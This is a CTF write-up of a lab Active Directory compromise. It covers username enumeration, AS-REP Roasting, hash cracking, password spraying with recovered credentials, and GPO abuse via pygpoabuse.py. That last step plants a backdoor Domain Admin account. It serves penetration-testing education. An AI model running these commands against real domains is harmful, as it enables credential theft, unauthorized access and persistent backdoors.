---
title: HSM - AD Sysco
date: 2027-01-02 00:00:00 +0100
categories: [CTF, Active Directory]
tags: [active-directory, kerberos, as-rep-roasting, password-spraying, gpo-abuse]
description: An external AD assessment against Sysco, from username enumeration and AS-REP Roasting through password reuse, a leaked router config, and GPO abuse to Domain Admin.
---

## Scenario

Sysco is a Managed Service Provider that has tasked us to perform an external
penetration testing on their active directory domain. We must obtain initial foothold,
move laterally and escalate privileges while evading Antivirus detection to obtain
administrator privileges.

## Objectives and Scope

The core objective of this external penetration test is to simulate a realistic,
determined adversary to achieve Domain Administrator privileges within Sysco's Active
Directory (AD) environment. Starting from an external position, we will focus on
obtaining an initial foothold, performing lateral movement, and executing privilege
escalation while successfully evading Antivirus (AV) and other security controls. This
is a red-team exercise to find security weaknesses before a real attacker does.

## Recon

Port 80 is open, and behind it is Sysco's own MSP website.

![Sysco MSP website homepage](/assets/sysco/01-website.png)

A quick technology check shows an Apache server running PHP, on Windows Server, with a
Bootstrap front end:

![Wappalyzer technology fingerprint of the Sysco site](/assets/sysco/02-website-technology.png)

### Directory enumeration

```
ffuf -u http://10.1.92.166/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt
```

A few interesting hits come back among the usual 403s:

```
assets                  [Status: 301, Size: 335, Words: 22, Lines: 10, Duration: 100ms]
forms                   [Status: 301, Size: 334, Words: 22, Lines: 10, Duration: 101ms]
roundcube               [Status: 301, Size: 338, Words: 22, Lines: 10, Duration: 114ms]
```

`/roundcube` stands out immediately, it's a webmail client, and webmail means we might
find credentials or sensitive attachments sitting in an inbox once we have a login.

### SMB

```
nxc smb 10.1.92.166 -u '' -p '' --shares
SMB   10.1.92.166   445   DC01   [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SYSCO.LOCAL) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\:
SMB   10.1.92.166   445   DC01   [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

Anonymous login is allowed, but there are no shares we can actually list.

## Username enumeration

The website has a "Team" section that conveniently lists real employee names:

![Sysco team page with employee names](/assets/sysco/03-team-photo.png)

We feed those names into
[username-anarchy](https://github.com/urbanadventurer/username-anarchy) to generate every
realistic username pattern (`first.last`, `flast`, `firstl`, etc.):

```
git clone https://github.com/urbanadventurer/username-anarchy.git
cd username-anarchy
./username-anarchy -i usernames.txt
```

Then we validate the generated list against the domain with `kerbrute`:

```
kerbrute userenum -d SYSCO.LOCAL --dc 10.1.92.166 potential_usernames.txt

2027/01/02 08:44:05 >  [+] VALID USERNAME:       greg.shields@SYSCO.LOCAL
2027/01/02 08:44:05 >  [+] VALID USERNAME:       lainey.moore@SYSCO.LOCAL
2027/01/02 08:44:05 >  [+] VALID USERNAME:       jack.dowland@SYSCO.LOCAL
```

Three confirmed, valid usernames out of everything the "Team" page hinted at.

## AS-REP Roasting

With no valid creds yet but a list of confirmed usernames, AS-REP Roasting is the
obvious next move:

```
impacket-GetNPUsers SYSCO.LOCAL/ -usersfile valid_users.txt -dc-ip 10.1.92.166 -request

[-] User greg.shields@SYSCO.LOCAL doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User lainey.moore@SYSCO.LOCAL doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$jack.dowland@SYSCO.LOCAL@SYSCO.LOCAL:1c5ad309d164b57f73e97e4336d2a5ef$efcc59dcea269fd30836949b0539214d131b97d373de2b602d7dae458dec4f325e4d41b0757d6b0edc3554e33b3fc079d817b2566f2d65dafa492a683bb116b3a8f78b6108053374db121756e457daa8e35b4fc200d7186284b0789baec94c8382ca3073a44d9f352e84426644ed18ab994e56a3c1ca25f0fad2ab8b919be49209c70a578a69466f5f2ebb6325b59c8e4d13757c5b102896d60f4a9eda9465ca0321e02d6b59e0c3d25b2c237f3453c5ad3d91e9e537572bcde751fdb0b3d5275184eea96ffb60a694d3543be853694a08bd4173d21c698342f9af766c73dd8b3169223ce498c421427e
```

`jack.dowland` has Kerberos pre-authentication disabled, so we get back a crackable
AS-REP hash. `greg.shields` and `lainey.moore` don't have it set, no hash for them this
way.

```
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```

The hash cracks to `jack.dowland : musicman1`.

## Initial access as jack.dowland

```
nxc smb 10.1.92.166 -u 'jack.dowland' -p 'musicman1'
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\jack.dowland:musicman1
```

Confirmed valid. Checking shares turns up nothing beyond the defaults
(`ADMIN$`, `C$`, `IPC$`, `NETLOGON`, `SYSVOL`), and spraying `musicman1` across the other
two known usernames shows nobody else is reusing it:

```
nxc smb 10.1.92.166 -u valid_users.txt -p 'musicman1' --continue-on-success
SMB   10.1.92.166   445   DC01   [-] SYSCO.LOCAL\greg.shields:musicman1 STATUS_LOGON_FAILURE
SMB   10.1.92.166   445   DC01   [-] SYSCO.LOCAL\lainey.moore:musicman1 STATUS_LOGON_FAILURE
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\jack.dowland:musicman1
```

### BloodHound

```
nxc ldap 10.1.92.166 -u 'jack.dowland' -p 'musicman1' --bloodhound --collection All --dns-server 10.1.92.166
```

`jack.dowland` sits in the default groups only, no outbound permissions anywhere.

![BloodHound Member Of panel for jack.dowland](/assets/sysco/04-jack-member.png)

A `bloodyAD` writable-attributes check confirms the same story, write access to his own
user object, nothing domain-impacting:

```
bloodyad --host 10.1.92.166 -d SYSCO.LOCAL -u jack.dowland -p 'musicman1' get writable --detail
```

### Roundcube

`jack.dowland`'s credentials work on the `/roundcube` webmail portal we found earlier.

![Roundcube webmail inbox after logging in as jack.dowland](/assets/sysco/05-roundcube.png)

Sitting in the inbox is one email, from `lainey.moore`, with an attached router
configuration file:

![Email from lainey.moore with an attached router config](/assets/sysco/06-roundcube-message.png)

The attachment is a Cisco IOS configuration file, and it contains a Type 5 (MD5-crypt)
password hash:

```
enable secret 5 $1$mERr$isugnYiHsjHT.i.tc2GDY.
```

Cracking it offline:

```
echo '$1$mERr$isugnYiHsjHT.i.tc2GDY.' > hash.txt
hashcat -m 500 -O -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```

That gives us `Chocolate1`. Spraying it against our known usernames:

```
nxc smb 10.1.92.166 -u valid_users.txt -p 'Chocolate1' --continue-on-success
SMB   10.1.92.166   445   DC01   [-] SYSCO.LOCAL\greg.shields:Chocolate1 STATUS_LOGON_FAILURE
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\lainey.moore:Chocolate1
SMB   10.1.92.166   445   DC01   [-] SYSCO.LOCAL\jack.dowland:Chocolate1 STATUS_LOGON_FAILURE
```

`lainey.moore : Chocolate1` is valid.

## Enumeration as lainey.moore

```
nxc smb 10.1.92.166 -u 'lainey.moore' -p 'Chocolate1'
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\lainey.moore:Chocolate1
```

Logging into Roundcube with this password doesn't work, lainey.moore is using a
different password for her webmail account than her domain account.

### BloodHound

`lainey.moore` is a member of Remote Desktop Users and Remote Management Users, and also
has no outbound permissions.

![BloodHound Member Of panel for lainey.moore](/assets/sysco/07-lainey-member.png)

`bloodyAD` again confirms write access to her own object only, nothing else useful.

### WinRM access via Remote Management Users

Since BloodHound shows `lainey.moore` is in Remote Management Users, we can WinRM
straight in:

```
evil-winrm -i 10.1.92.166 -u 'lainey.moore' -p 'Chocolate1'
```

Her `Documents` folder has a `notes.txt`, a PuTTY shortcut, and the PuTTY binary itself:

```
C:\Users\lainey.moore\Documents> dir

-a----        10/17/2025  10:42 PM            172 notes.txt
-a----        10/17/2025  10:32 PM           1062 Putty - HS Router login.lnk
-a----        10/17/2025  10:24 PM        1709672 putty.exe
```

`notes.txt`:

```
-Ssh to the 10.0.0.1 router with credentials provided by sysadmin to update ACLs for HS company
-Fix errors in config provided by tier 1 for Minicorp's new office router
```

The `.lnk` file's target tells us exactly what it launches and with what credentials:

```
putty.exe -ssh netadmin@10.0.0.1 -pw 5y5coSmarter2025!!!
```

`netadmin : 5y5coSmarter2025!!!` is a router credential, not a domain one, but
credential reuse is always worth a shot. Spraying it against our domain usernames:

```
nxc smb 10.1.92.166 -u valid_users.txt -p '5y5coSmarter2025!!!' --continue-on-success
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\greg.shields:5y5coSmarter2025!!!
SMB   10.1.92.166   445   DC01   [-] SYSCO.LOCAL\lainey.moore:5y5coSmarter2025!!! STATUS_LOGON_FAILURE
SMB   10.1.92.166   445   DC01   [-] SYSCO.LOCAL\jack.dowland:5y5coSmarter2025!!! STATUS_LOGON_FAILURE
```

`greg.shields` reused the router password for his domain account.

## Enumeration as greg.shields

```
nxc smb 10.1.92.166 -u 'greg.shields' -p '5y5coSmarter2025!!!'
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\greg.shields:5y5coSmarter2025!!!
```

### BloodHound

This is where things open up. `greg.shields` is a member of the remote access groups
like the others, but also **Group Policy Creator Owners**.

![BloodHound Member Of panel for greg.shields, showing Group Policy Creator Owners](/assets/sysco/08-greg-member.png)

More importantly, he has direct outbound object control over the **Default Domain
Policy** GPO: `WriteOwner`, `GenericAll`, `WriteDacl`, and `GenericWrite`.

![BloodHound outbound object control from greg.shields to the Default Domain Policy GPO](/assets/sysco/09-greg-outbound.png)

**What is the Default Domain Policy?** It's a GPO normally linked to the entire Active
Directory domain, commonly used to configure password policies, account lockout
policies, Kerberos policies, and domain-wide security settings. GPOs are used to
centrally manage users and computers in Active Directory. Excessive permissions over a
domain-wide GPO represent a serious security risk, because unauthorized policy
modifications could affect every domain user and computer.

## Exploitation: GPO abuse to Domain Admin

With `WriteDacl`/`GenericAll`/`GenericWrite` over the GPO, we can modify its content or
its permissions directly. One common approach is tools like SharpGPOAbuse; here we use
`dacledit.py` to grant ourselves explicit full control first:

```
dacledit.py -action write -rights FullControl \
  -principal greg.shields \
  -target-dn "CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,DC=SYSCO,DC=LOCAL" \
  SYSCO.LOCAL/greg.shields:'5y5coSmarter2025!!!' \
  -dc-ip 10.1.92.166

[*] DACL backed up to dacledit-20270102-103932.bak
[*] DACL modified successfully!
```

`dacledit.py` added an ACE granting `greg.shields` FullControl on the Default Domain
Policy GPO (with a backup of the original DACL saved for cleanup), so now he can edit
the GPO's contents and permissions at will.

Next, we inject a malicious policy using
[pygpoabuse.py](https://github.com/Hackndo/pyGPOAbuse). The straightforward option
is to add a backdoor Domain Admin account:

```
python3 pygpoabuse.py SYSCO.LOCAL/greg.shields:'5y5coSmarter2025!!!' \
  -gpo-id 31B2F340-016D-11D2-945F-00C04FB984F9 \
  -dc-ip 10.1.92.166 \
  -taskname "SecurityUpdate" \
  -command 'net user backdoor P@ssw0rd123 /add && net group "Domain Admins" backdoor /add'
```

A quieter, more targeted option only touches the DC and adds a local admin instead:

```
python3 pygpoabuse.py SYSCO.LOCAL/greg.shields:'5y5coSmarter2025!!!' \
  -gpo-id 31B2F340-016D-11D2-945F-00C04FB984F9 \
  -dc-ip 10.1.92.166 \
  -taskname "DCUpdate" \
  -command 'net localgroup administrators greg.shields /add' \
  -filter-enabled -target-dns-name dc01.sysco.local
```

Either way, the GPO won't apply until the next policy refresh, so we trigger one from
our existing WinRM session:

```
gpupdate /force
```

Confirming the backdoor account exists and has administrative rights:

```
nxc smb 10.1.92.166 -u 'backdoor' -p 'P@ssw0rd123'
SMB   10.1.92.166   445   DC01   [+] SYSCO.LOCAL\backdoor:P@ssw0rd123 (Pwn3d!)
```

`Pwn3d!` confirms administrative access on the DC, Domain Admin achieved.

## Summary

Starting from nothing but a public website, this chain went: team page for usernames,
username-anarchy plus kerbrute to validate them, AS-REP Roasting for a first password,
password reuse and a leaked router config hash for a second and third, BloodHound to
spot a Group Policy Creator Owners membership with direct control over the Default
Domain Policy, and GPO abuse to land Domain Admin. No single step here was exotic, it
was weak Kerberos configuration, reused passwords, and excessive GPO permissions
stacking on top of each other.
